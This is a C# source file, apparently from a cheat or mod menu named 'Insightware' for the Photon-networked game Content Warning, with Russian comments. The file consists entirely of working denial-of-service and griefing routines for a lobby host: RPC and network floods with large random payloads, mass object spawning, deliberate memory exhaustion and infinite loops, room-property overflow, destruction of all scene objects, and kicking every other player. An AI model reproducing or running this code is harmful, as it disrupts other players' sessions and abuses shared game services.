using ContentWarning;
using Photon.Pun;
using System;
using System.Collections.Generic;
using System.Linq;
using System.Reflection;
using System.Threading;
using UnityEngine;
using Hashtable = ExitGames.Client.Photon.Hashtable;

namespace Insightware
{
    public class LobbyController : MonoBehaviour
    {
        private static MainController mainController;
        private static bool initialized = false;

        public static void Initialize(MainController controller)
        {
            mainController = controller;
            initialized = true;
            MainController.logger.LogInfo("🎮 LobbyController инициализирован");
        }

        // ==================== CRASH МЕТОДЫ ====================

        /// <summary>
        /// Флудит RPC вызовами для перегрузки сети
        /// </summary>
        public static void CrashLobbyRPCFlood()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                Notification.Info("Crash", "Starting RPC flood...", NotificationDuration.med);
                MainController.logger.LogInfo("💥 Starting RPC flood attack...");

                PhotonView[] views = UnityEngine.Object.FindObjectsOfType<PhotonView>();
                if (views.Length == 0)
                {
                    MainController.logger.LogError("No PhotonViews found!");
                    return;
                }

                ThreadPool.QueueUserWorkItem((state) =>
                {
                    try
                    {
                        for (int i = 0; i < 10000; i++)
                        {
                            foreach (PhotonView view in views)
                            {
                                if (view != null)
                                {
                                    try
                                    {
                                        view.RPC("RPCA_SlowFor", RpcTarget.All, new object[] { 0.001f, 999f });
                                        view.RPC("RPCA_PlayerDie", RpcTarget.All, new object[0]);
                                        view.RPC("RPCA_OpenDoor", RpcTarget.All, new object[0]);
                                        view.RPC("RPCA_CloseDoor", RpcTarget.All, new object[0]);
                                        view.RPC("RPCA_SyncTransform", RpcTarget.All, new object[] {
                                            Vector3.zero,
                                            Quaternion.identity
                                        });

                                        byte[] largeData = new byte[60000];
                                        new System.Random().NextBytes(largeData);
                                        view.RPC("RPCA_SyncData", RpcTarget.All, new object[] { largeData });
                                    }
                                    catch { }
                                }
                            }

                            if (i % 500 == 0)
                            {
                                System.GC.Collect();
                            }
                        }
                    }
                    catch (Exception ex)
                    {
                        MainController.logger.LogError($"RPC flood thread error: {ex.Message}");
                    }
                });

                MainController.logger.LogInfo("💥 RPC flood started!");
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"RPC flood error: {ex.Message}");
            }
        }

        /// <summary>
        /// Спавнит тысячи объектов для перегрузки
        /// </summary>
        public static void CrashLobbyInstantiateFlood()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                Notification.Info("Crash", "Spawning thousands of objects...", NotificationDuration.med);
                MainController.logger.LogInfo("💥 Starting instantiate flood...");

                ItemInstance[] items = UnityEngine.Object.FindObjectsOfType<ItemInstance>();
                if (items.Length == 0)
                {
                    MainController.logger.LogError("No items found to duplicate!");
                    return;
                }

                Item randomItem = items[UnityEngine.Random.Range(0, items.Length)].item;

                ThreadPool.QueueUserWorkItem((state) =>
                {
                    try
                    {
                        for (int i = 0; i < 5000; i++)
                        {
                            try
                            {
                                Vector3 spawnPos = new Vector3(
                                    UnityEngine.Random.Range(-100f, 100f),
                                    UnityEngine.Random.Range(-20f, 20f),
                                    UnityEngine.Random.Range(-100f, 100f)
                                );

                                if (Player.localPlayer != null)
                                {
                                    Player.localPlayer.RequestCreatePickup(
                                        randomItem,
                                        new ItemInstanceData(Guid.NewGuid()),
                                        spawnPos,
                                        Quaternion.identity
                                    );
                                }
                            }
                            catch { }

                            if (i % 100 == 0)
                            {
                                System.GC.Collect();
                            }
                        }
                    }
                    catch (Exception ex)
                    {
                        MainController.logger.LogError($"Instantiate flood thread error: {ex.Message}");
                    }
                });

                MainController.logger.LogInfo("💥 Instantiate flood started!");
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Instantiate flood error: {ex.Message}");
            }
        }

        /// <summary>
        /// Создает утечку памяти
        /// </summary>
        public static void CrashLobbyMemoryLeak()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                MainController.logger.LogInfo("💥 Starting memory leak attack...");
                Notification.Info("Crash", "Memory leak attack started!", NotificationDuration.med);

                List<byte[]> memoryLeak = new List<byte[]>();

                ThreadPool.QueueUserWorkItem((state) =>
                {
                    try
                    {
                        while (true)
                        {
                            try
                            {
                                byte[] data = new byte[10000000];
                                memoryLeak.Add(data);
                                new System.Random().NextBytes(data);
                                System.GC.Collect();
                                string hugeString = new string('X', 100000);
                                Thread.Sleep(1);
                            }
                            catch (OutOfMemoryException)
                            {
                                MainController.logger.LogError("Memory leak attack: OUT OF MEMORY!");
                                break;
                            }
                            catch { }
                        }
                    }
                    catch (Exception ex)
                    {
                        MainController.logger.LogError($"Memory leak thread error: {ex.Message}");
                    }
                });

                MainController.logger.LogInfo("💥 Memory leak attack started!");
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Memory leak error: {ex.Message}");
            }
        }

        /// <summary>
        /// Уничтожает все объекты в сцене
        /// </summary>
        public static void DestroyEverything()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                Notification.Info("Crash", "Destroying all objects...", NotificationDuration.med);
                MainController.logger.LogInfo("💥 Destroying everything...");

                int destroyedCount = 0;

                PhotonView[] views = UnityEngine.Object.FindObjectsOfType<PhotonView>();
                foreach (PhotonView view in views)
                {
                    if (view != null && view.IsMine)
                    {
                        try
                        {
                            PhotonNetwork.Destroy(view.gameObject);
                            destroyedCount++;
                        }
                        catch { }
                    }
                }

                ItemInstance[] items = UnityEngine.Object.FindObjectsOfType<ItemInstance>();
                foreach (ItemInstance item in items)
                {
                    if (item != null)
                    {
                        try
                        {
                            UnityEngine.Object.Destroy(item.gameObject);
                            destroyedCount++;
                        }
                        catch { }
                    }
                }

                Pickup[] pickups = UnityEngine.Object.FindObjectsOfType<Pickup>();
                foreach (Pickup pickup in pickups)
                {
                    if (pickup != null)
                    {
                        try
                        {
                            UnityEngine.Object.Destroy(pickup.gameObject);
                            destroyedCount++;
                        }
                        catch { }
                    }
                }

                Player[] monsters = UnityEngine.Object.FindObjectsOfType<Player>()
                    .Where(p => p != null && p.ai)
                    .ToArray();

                foreach (Player monster in monsters)
                {
                    if (monster != null && monster.refs != null && monster.refs.view != null)
                    {
                        try
                        {
                            PhotonNetwork.Destroy(monster.refs.view.gameObject);
                            destroyedCount++;
                        }
                        catch { }
                    }
                }

                GameObject[] taggedItems = GameObject.FindGameObjectsWithTag("Item");
                foreach (GameObject obj in taggedItems)
                {
                    if (obj != null)
                    {
                        try
                        {
                            UnityEngine.Object.Destroy(obj);
                            destroyedCount++;
                        }
                        catch { }
                    }
                }

                MainController.logger.LogInfo($"💥 Destroyed {destroyedCount} objects!");
                Notification.Info("Crash", $"Destroyed {destroyedCount} objects!", NotificationDuration.med);
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Destroy everything error: {ex.Message}");
            }
        }

        /// <summary>
        /// Кикает всех игроков из комнаты
        /// </summary>
        public static void KickAllPlayers()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                MainController.logger.LogInfo("👢 Kicking all players...");
                Notification.Info("Crash", "Kicking all players...", NotificationDuration.med);

                Photon.Realtime.Player[] players = PhotonNetwork.CurrentRoom?.Players?.Values?.ToArray() ?? new Photon.Realtime.Player[0];
                int kickedCount = 0;

                foreach (Photon.Realtime.Player player in players)
                {
                    if (player != null && !player.IsMasterClient && player != PhotonNetwork.LocalPlayer)
                    {
                        try
                        {
                            PhotonNetwork.CloseConnection(player);
                            kickedCount++;
                            MainController.logger.LogInfo($"Kicked: {player.NickName}");
                        }
                        catch (Exception ex)
                        {
                            MainController.logger.LogError($"Failed to kick {player.NickName}: {ex.Message}");
                        }
                    }
                }

                if (kickedCount == 0)
                {
                    if (PhotonNetwork.CurrentRoom != null)
                    {
                        PhotonNetwork.CurrentRoom.IsOpen = false;
                        PhotonNetwork.CurrentRoom.IsVisible = false;
                        MainController.logger.LogInfo("Room closed and hidden");
                    }

                    PhotonView[] views = UnityEngine.Object.FindObjectsOfType<PhotonView>();
                    foreach (PhotonView view in views)
                    {
                        if (view != null && view.IsMine)
                        {
                            try
                            {
                                view.RPC("RPCA_DisconnectPlayer", RpcTarget.All, new object[0]);
                            }
                            catch { }
                        }
                    }
                }

                MainController.logger.LogInfo($"👢 Kicked {kickedCount} players!");
                Notification.Info("Crash", $"Kicked {kickedCount} players!", NotificationDuration.med);
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Kick all error: {ex.Message}");
            }
        }

        /// <summary>
        /// Вызывает краш через бесконечный цикл
        /// </summary>
        public static void CrashLobbyInfiniteLoop()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                MainController.logger.LogInfo("💥 Starting infinite loop crash...");
                Notification.Info("Crash", "Infinite loop started!", NotificationDuration.med);

                ThreadPool.QueueUserWorkItem((state) =>
                {
                    try
                    {
                        while (true)
                        {
                            for (int i = 0; i < int.MaxValue; i++)
                            {
                                double result = Math.Sin(i) * Math.Cos(i) * Math.Tan(i);
                                if (i % 1000000 == 0)
                                {
                                    byte[] data = new byte[1000000];
                                    new System.Random().NextBytes(data);
                                }
                            }
                        }
                    }
                    catch (Exception ex)
                    {
                        MainController.logger.LogError($"Infinite loop thread error: {ex.Message}");
                    }
                });

                MainController.logger.LogInfo("💥 Infinite loop crash started!");
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Infinite loop error: {ex.Message}");
            }
        }

        /// <summary>
        /// Перегружает сеть спамом через RPC
        /// </summary>
        public static void CrashLobbyNetworkSpam()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                MainController.logger.LogInfo("💥 Starting network spam...");
                Notification.Info("Crash", "Network spam started!", NotificationDuration.med);

                ThreadPool.QueueUserWorkItem((state) =>
                {
                    try
                    {
                        PhotonView[] views = UnityEngine.Object.FindObjectsOfType<PhotonView>();

                        while (true)
                        {
                            try
                            {
                                foreach (PhotonView view in views)
                                {
                                    if (view != null && view.IsMine)
                                    {
                                        try
                                        {
                                            byte[] largeData = new byte[50000];
                                            new System.Random().NextBytes(largeData);

                                            view.RPC("RPCA_SyncTransform", RpcTarget.All, new object[] {
                                                UnityEngine.Random.insideUnitSphere * 1000,
                                                UnityEngine.Random.rotation,
                                                largeData
                                            });

                                            view.RPC("RPCA_SlowFor", RpcTarget.All, new object[] {
                                                0.001f,
                                                999f
                                            });
                                        }
                                        catch { }
                                    }
                                }

                                if (PhotonNetwork.CurrentRoom != null)
                                {
                                    Hashtable properties = new Hashtable();
                                    properties["crash_" + UnityEngine.Random.Range(0, 99999)] = UnityEngine.Random.Range(0, 99999);
                                    PhotonNetwork.CurrentRoom.SetCustomProperties(properties);
                                }

                                Thread.Sleep(5);
                            }
                            catch { }
                        }
                    }
                    catch (Exception ex)
                    {
                        MainController.logger.LogError($"Network spam thread error: {ex.Message}");
                    }
                });

                MainController.logger.LogInfo("💥 Network spam started!");
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Network spam error: {ex.Message}");
            }
        }

        /// <summary>
        /// Крашит лобби через переполнение комнаты
        /// </summary>
        public static void CrashLobbyOverflow()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                MainController.logger.LogInfo("💥 Starting lobby overflow...");
                Notification.Info("Crash", "Lobby overflow started!", NotificationDuration.med);

                ThreadPool.QueueUserWorkItem((state) =>
                {
                    try
                    {
                        for (int i = 0; i < 1000; i++)
                        {
                            try
                            {
                                Hashtable properties = new Hashtable();
                                for (int j = 0; j < 100; j++)
                                {
                                    properties["player_" + i + "_" + j] = "fake_" + UnityEngine.Random.Range(0, 99999);
                                }

                                if (PhotonNetwork.CurrentRoom != null)
                                {
                                    PhotonNetwork.CurrentRoom.SetCustomProperties(properties);
                                }
                            }
                            catch { }

                            if (i % 10 == 0)
                            {
                                System.GC.Collect();
                            }
                        }
                    }
                    catch (Exception ex)
                    {
                        MainController.logger.LogError($"Overflow thread error: {ex.Message}");
                    }
                });

                MainController.logger.LogInfo("💥 Lobby overflow started!");
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Overflow error: {ex.Message}");
            }
        }

        /// <summary>
        /// Вызывает Exception для краша
        /// </summary>
        public static void CrashLobbyException()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                MainController.logger.LogInfo("💥 Throwing crash exception...");
                Notification.Info("Crash", "Throwing exception!", NotificationDuration.med);

                ThreadPool.QueueUserWorkItem((state) =>
                {
                    try
                    {
                        throw new Exception("Lobby crash initiated by Insightware!");
                    }
                    catch (Exception ex)
                    {
                        MainController.logger.LogError($"Crash exception: {ex.Message}");

                        try
                        {
                            var method = typeof(Application).GetMethod("Quit",
                                BindingFlags.Public | BindingFlags.Static,
                                null, new Type[] { typeof(int) }, null);
                            if (method != null)
                            {
                                method.Invoke(null, new object[] { 0 });
                            }
                        }
                        catch { }
                    }
                });

                MainController.logger.LogInfo("💥 Exception crash started!");
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Exception crash error: {ex.Message}");
            }
        }

        /// <summary>
        /// Меняет настройки комнаты для дестабилизации
        /// </summary>
        public static void DestabilizeRoom()
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                MainController.logger.LogInfo("💥 Destabilizing room...");
                Notification.Info("Crash", "Destabilizing room!", NotificationDuration.med);

                if (PhotonNetwork.CurrentRoom != null)
                {
                    PhotonNetwork.CurrentRoom.IsOpen = false;
                    PhotonNetwork.CurrentRoom.IsVisible = false;
                    PhotonNetwork.CurrentRoom.MaxPlayers = 0;

                    Hashtable properties = new Hashtable();
                    for (int i = 0; i < 100; i++)
                    {
                        properties["crash_prop_" + i] = new string('X', 10000);
                    }
                    PhotonNetwork.CurrentRoom.SetCustomProperties(properties);

                    try
                    {
                        var roomField = typeof(PhotonNetwork).GetField("room",
                            BindingFlags.NonPublic | BindingFlags.Static);
                        if (roomField != null)
                        {
                            roomField.SetValue(null, null);
                        }
                    }
                    catch { }
                }

                MainController.logger.LogInfo("💥 Room destabilized!");
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Destabilize room error: {ex.Message}");
            }
        }

        /// <summary>
        /// Пытается изменить имя комнаты через рефлексию
        /// </summary>
        public static void ChangeRoomName(string newName)
        {
            try
            {
                if (!PhotonNetwork.IsMasterClient)
                {
                    Notification.Error("Crash", "You must be the host!", NotificationDuration.med);
                    return;
                }

                if (PhotonNetwork.CurrentRoom == null)
                {
                    MainController.logger.LogError("Room is null!");
                    return;
                }

                // Пытаемся изменить имя комнаты через рефлексию
                var roomType = PhotonNetwork.CurrentRoom.GetType();
                var nameField = roomType.GetField("name",
                    BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Instance);

                if (nameField != null)
                {
                    nameField.SetValue(PhotonNetwork.CurrentRoom, newName);
                    MainController.logger.LogInfo($"Room name changed to: {newName}");
                    Notification.Info("Room", $"Room name changed!", NotificationDuration.med);
                }
                else
                {
                    // Альтернативный способ через свойство
                    var nameProperty = roomType.GetProperty("Name",
                        BindingFlags.Public | BindingFlags.NonPublic | BindingFlags.Instance);

                    if (nameProperty != null && nameProperty.CanWrite)
                    {
                        nameProperty.SetValue(PhotonNetwork.CurrentRoom, newName);
                        MainController.logger.LogInfo($"Room name changed to: {newName}");
                        Notification.Info("Room", $"Room name changed!", NotificationDuration.med);
                    }
                    else
                    {
                        MainController.logger.LogError("Cannot change room name!");
                    }
                }
            }
            catch (Exception ex)
            {
                MainController.logger.LogError($"Change room name error: {ex.Message}");
            }
        }
    }
}